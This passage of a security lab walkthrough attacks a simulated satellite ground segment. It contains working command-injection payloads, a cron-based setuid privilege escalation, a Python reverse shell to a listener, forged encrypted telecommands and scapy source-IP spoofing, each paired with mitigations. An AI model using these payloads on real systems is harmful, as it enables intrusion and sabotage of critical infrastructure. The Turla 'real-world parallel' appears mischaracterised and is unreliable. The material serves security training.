that script is **world-writable**. Overwrite it so root builds you a setuid-root shell:

```bash
curl -s -X POST http://172.28.2.20:8088/diagnostics/ping \
  -H 'Content-Type: application/json' \
  -d '{"host": "127.0.0.1; printf \"#!/bin/sh\\ncp /bin/bash /tmp/rootbash\\nchmod 4755 /tmp/rootbash\\n\" > /opt/relay/sync.sh; echo WROTE; cat /opt/relay/sync.sh"}' \
  | python3 -m json.tool
```

Wait up to 60 seconds for cron to run it as root, then use the setuid shell:

```bash
sleep 60
curl -s -X POST http://172.28.2.20:8088/diagnostics/ping \
  -H 'Content-Type: application/json' \
  -d '{"host": "127.0.0.1; /tmp/rootbash -p -c id"}' | python3 -m json.tool
```
```
"output": "... uid=1000(relaysvc) euid=0(root) ... "
```

`euid=0`. You are root on the relay. Every further command wraps in `/tmp/rootbash -p -c '…'`.

### 4. (Recommended) get an interactive root shell

Stateless curl-exec is painful for the Python you'll run in guides 06–07. Catch a shell on the
jump-host instead. On the **jump-host**: `nc -lvnp 4444`. Then fire a reverse shell from the
relay via the injection (the relay can reach the jump-host on satnet):

```bash
curl -s -X POST http://172.28.2.20:8088/diagnostics/ping -H 'Content-Type: application/json' \
  -d '{"host": "127.0.0.1; /tmp/rootbash -p -c \"python3 -c \\\"import socket,subprocess,os;s=socket.socket();s.connect((\\x27172.28.2.5\\x27,4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\\x27/bin/bash\\x27,\\x27-i\\x27])\\\"\"}'
```

Your `nc` listener now has an interactive **root** shell on `ground-relay`. (If the quoting
fights you, drop the Python to a file via one injection — `printf '…' > /tmp/s.py` — then run
`/tmp/rootbash -p -c 'python3 /tmp/s.py'`.)

### 5. Watch the dashboard light up

The instant `sync.sh` changed, `fleet-ops` detected the tamper: the **Relay topology** panel
flips `ground-relay` to COMPROMISED and its links to bravo/charlie light up, `/status` now
reports `compromised: true`, and an event-log line records it. The blast radius just became
fleet-wide — live, on screen.

---

## Vulnerability

- **OS command injection:** `/diagnostics/ping` passes user input to a shell unsanitised.
- **Writable root-cron script:** a world-writable file executed as root on a timer is a textbook
  local privilege escalation.
- **Over-connected host:** one container bridging three sensitive networks turns a single RCE
  into fleet-wide reach.

## Mitigation

| Control | Fix |
|---|---|
| No shell-out | Use a library/`subprocess` with an argument list, never `shell=True` on user input; validate host as an IP |
| Cron hygiene | Root-run scripts owned by root, mode `0755`, not world-writable; least-privilege cron |
| Segmentation | Don't bridge multiple satellite networks in one host; separate, firewalled relays |

## Real-World Parallel

Command injection in network-appliance management endpoints plus weak local hardening is a
recurring path from a foothold to full device control — and ground-segment relays that bridge
mission networks make that control catastrophic.

## Next Step

→ [06: Bravo & Charlie Pivot](#06_bravo_charlie_pivot): from your root shell on the relay,
reach the isolated satellites and command them with the reused fleet key.

---

<a id="06_bravo_charlie_pivot"></a>

# 06: Bravo & Charlie Pivot

> **Position:** root shell on `ground-relay` (guide 05), fleet key derived (guide 04). The relay
> sits on `relay-bravo-net` (`172.28.3.1`) and `relay-charlie-net` (`172.28.4.1`). Targets:
> `sat-bravo 172.28.3.10` and `sat-charlie 172.28.4.10` — TC uplinks on `:7001`, encrypted.

## Objective

Reach the two satellites that were unreachable from everywhere else and command them using the
**reused fleet key**, proving that compromising alpha + the relay equals controlling the whole
constellation.

---

## Background

Bravo and charlie never touched `satnet`; the only reason you can see them now is that you are
root on the one box with a leg on their networks. Their TM and TC are AES-128-CBC under
`derive_key("R3lay-Trust-2024")` — the key you already recovered from alpha. The toolkit is at
`/opt/ccsds.py` on the relay; `derive_key`, `build_tc_enc`, and `decode_tm_enc` handle the
envelope. Run everything below in your **root shell on the relay**.

```bash
cd /opt
```

### 1. Confirm they are reachable now

```bash
ping -c1 172.28.3.10 && ping -c1 172.28.4.10
```

Both answer — from the relay. (From `satnet`, or `jump-host`, they never will.)

### 2. Command bravo with the reused key

```bash
python3 - <<'EOF'
import socket
from ccsds import derive_key, build_tc_enc
key = derive_key("R3lay-Trust-2024")           # the fleet key from alpha
T = ("172.28.3.10", 7001)
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.sendto(build_tc_enc(key, 1, 0x02, bytes([2])), T)   # SET_MODE EMERGENCY (encrypted envelope)
s.sendto(build_tc_enc(key, 2, 0x01, bytes([1, 0])), T)# SWITCH_POWER rail 1 OFF
print("bravo: sent encrypted SET_MODE + SWITCH_POWER")
EOF
```

The relay log shows `sat-bravo` reporting `decrypted OK (fleet key)` and executing the commands.
On `fleet-ops`, bravo's console (now live, because the relay forwards its telemetry since the
privesc) flips to EMERGENCY and drops rail 1 — the same key opened a satellite on a network you
reached only by owning the relay.

### 3. Prove the key is identical — dump bravo's own firmware

Bravo encrypts its unicast reply, so decrypt it with the same key:

```bash
python3 - <<'EOF'
import socket, struct
from ccsds import derive_key, build_tc_enc, decrypt_env
key = derive_key("R3lay-Trust-2024")
T = ("172.28.3.10", 7001)
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.bind(("0.0.0.0", 54055)); s.settimeout(3)
s.sendto(build_tc_enc(key, 3, 0x04, struct.pack(">IH", 0x2000, 16)), T)   # MEMORY_DUMP
blob, _ = s.recvfrom(4096)
print("bravo 0x2000 (decrypted):", decrypt_env(key, blob).decode(errors="replace"))
EOF
```
```
bravo 0x2000 (decrypted): R3lay-Trust-2024
```

Same passphrase baked into bravo's firmware — confirming one key across the fleet.

### 4. Repeat for charlie

```bash
python3 - <<'EOF'
import socket
from ccsds import derive_key, build_tc_enc
key = derive_key("R3lay-Trust-2024")
T = ("172.28.4.10", 7001)
socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(build_tc_enc(key, 1, 0x02, bytes([2])), T)
print("charlie: sent encrypted SET_MODE EMERGENCY")
EOF
```

All three spacecraft now answer to you. On the dashboard, the relay-topology panel shows both
links live and all three consoles streaming.

---

## Vulnerability

- **Key reuse realised:** the key recovered from the weakest node commands the strongest. No
  per-satellite material means no containment.
- **Isolation defeated by one pivot:** network isolation of bravo/charlie protected them only as
  long as the single bridging host stood — and it didn't.
- **Encryption without authentication of the commander:** holding the key is sufficient to both
  read and command; there is no separate operator identity or signing.

## Mitigation

| Control | Fix |
|---|---|
| Unique keys per spacecraft | Compromise of one node cannot command another |
| Command authentication | Per-operator signing (CCSDS SDLS) distinct from the bulk-encryption key |
| Relay least privilege | A relay should forward, not hold the ability to be rooted into fleet control |

## Real-World Parallel

**Turla APT (2015):** reused static uplink keys let a single recovered key ride across many
links. Here, one firmware passphrase is the whole constellation's front door.

## Next Step

→ [07: Contact Window Hijack](#07_contact_window_hijack): the last act — forge the contact
scheduler's trusted feed by source IP and command outside the real window.

---

<a id="07_contact_window_hijack"></a>

# 07: Contact Window Hijack

> **Position:** root shell on `ground-relay` (satnet `172.28.2.20`, `NET_RAW`). Targets:
> `contact-scheduler 172.28.2.11` (UDP `9001`, web `8099`) and its trusted feed
> `ephemeris-feed 172.28.2.12`. Goal: command a satellite *outside* its real contact window.

## Objective

Spoof the ephemeris feed's **source IP** to flip the scheduler's `window_open` flag on demand,
then push a telecommand through `/submit-command` while the real contact window is closed.

---

## Background

`contact-scheduler` forwards telecommands to `sat-alpha` only while a contact window is open. It
learns the window state from UDP packets on port `9001` and trusts them based on **one thing**:
the packet's source IP equals `172.28.2.12` (ephemeris-feed). Nothing authenticates the payload.
On `satnet`, source-IP spoofing within the subnet sails past reverse-path filtering — and raw
sockets need `NET_RAW`, which your rooted relay foothold has. (This spoof can't go through the
TCP SOCKS pivot, which is exactly why you run it from a satnet host.)

Keep `fleet-ops → CONTACT SCHEDULER` tab open (it embeds the scheduler's live page) — the
recording payoff is a command accepted while the countdown still reads "closed".

---

## Steps

### 1. See the window is closed

```bash
curl -s http://172.28.2.11:8099/schedule | python3 -m json.tool
```
```json
{"window_open": false, "next_window_eta_s": 134, "window_closes_in_s": null, ...}
```

### 2. Confirm the gate rejects you now

```bash
curl -s -o /dev/null -w "%{http_code}\n" -X POST http://172.28.2.11:8099/submit-command \
  -H 'Content-Type: application/json' -d '{"fn_code": 2, "args_hex": "02"}'
```
```
403
```

Window closed → `403 window closed`. Legitimately you'd wait ~2 minutes for the next pass.

### 3. Forge the feed — spoof ephemeris-feed's source IP

In your **root shell on the relay**, send UDP packets claiming to come from `172.28.2.12`. Loop
them, because the real feed re-asserts `window_open:false` every 2 seconds:

```bash
cat > /tmp/spoof.py <<'EOF'
import json, time
from scapy.all import IP, UDP, send
payload = json.dumps({"window_open": True, "ts": int(time.time()*1000)}).encode()
pkt = IP(src="172.28.2.12", dst="172.28.2.11")/UDP(sport=9001, dport=9001)/payload
send(pkt, count=200, inter=0.2, verbose=0)   # ~40s of "window open", 5x/s
print("spoofing window_open=True as 172.28.2.12 ...")
EOF
/tmp/rootbash -p -c 'python3 /tmp/spoof.py' &
```

(If you took the interactive root shell from guide 05, just `python3 /tmp/spoof.py &`.)

### 4. Command through the now-forced-open window

While the spoof loop runs:

```bash
curl -s -X POST http://172.28.2.11:8099/submit-command \
  -H 'Content-Type: application/json' -d '{"fn_code": 2, "args_hex": "02"}' | python3 -m json.tool
```
```json
{"status": "accepted", "forwarded_to": "172.28.2.10:7001", "fn_code": 2}
```

Accepted and forwarded to `sat-alpha` — **while the real schedule still says the window is
closed.** On the scheduler's page (and the `fleet-ops` CONTACT WINDOW light), the countdown
still reads "Window opens in 01:xx", the light flips to ARMED off-schedule, and the command log
shows your `ACCEPTED` line tagged *outside the scheduled window*. That mismatch, on screen, is
the proof the window was forged, not waited for.

### 5. Stop the spoof

```bash
kill %1 2>/dev/null    # stop the background spoof loop; the real feed reverts the flag in ~2s
```

---

## Vulnerability

- **Source-IP trust:** authorization rests entirely on a trivially spoofable UDP source address;
  the payload is never authenticated.
- **No integrity/freshness on the feed:** no signature, nonce, or timestamp validation on
  ephemeris updates.
- **Security decision on unauthenticated input:** a safety-critical gate (the contact window) is
  driven directly by untrusted network data.

## Mitigation

| Control | Fix |
|---|---|
| Authenticate the feed | Sign ephemeris packets (HMAC/asymmetric); reject unsigned/stale |
| Don't trust source IP | Source IP is not identity; use cryptographic peer auth (mTLS/IPsec) |
| Validate freshness | Monotonic timestamps/nonces to defeat forged and replayed updates |
| Independent window check | Derive the window from signed ephemeris + an authenticated clock, not a single UDP flag |

## Real-World Parallel

**GPS/GNSS spoofing — UT Austin yacht demo (2013):** researchers fed a ship's navigation a
counterfeit but valid-looking signal and steered it off course. Same class of failure: a system
making decisions on unauthenticated, spoofable external input.

## Engagement complete

From an external web app you reached fleet-wide satellite command authority: **IDOR → VPN pivot
→ unauthenticated TC → firmware key recovery → fleet key reuse → relay command injection + cron
privesc → isolated-satellite control → contact-window forgery.** Every step is a bread-and-butter
technique — applied to a ground segment. Reset the fleet from the `fleet-ops` dashboard or with
`docker compose restart`.
